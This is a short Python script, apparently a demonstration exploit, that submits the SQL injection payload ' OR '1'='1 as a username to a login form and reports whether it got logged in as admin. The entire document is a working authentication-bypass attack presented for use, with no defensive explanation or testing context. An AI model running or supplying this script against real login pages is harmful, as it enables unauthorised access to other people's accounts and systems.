import requests
def exploit_sql_injection(url):
    payload = "' OR '1'='1"
    data = {"username": payload, "password": "anything"}
    response = requests.post(url, data=data)

    if "Welcome" in response.text:
        print("SQL Injection successful! Logged in as admin.")
    else:
        print("Injection failed.")
# Example usage
exploit_sql_injection("http://example.com/login")
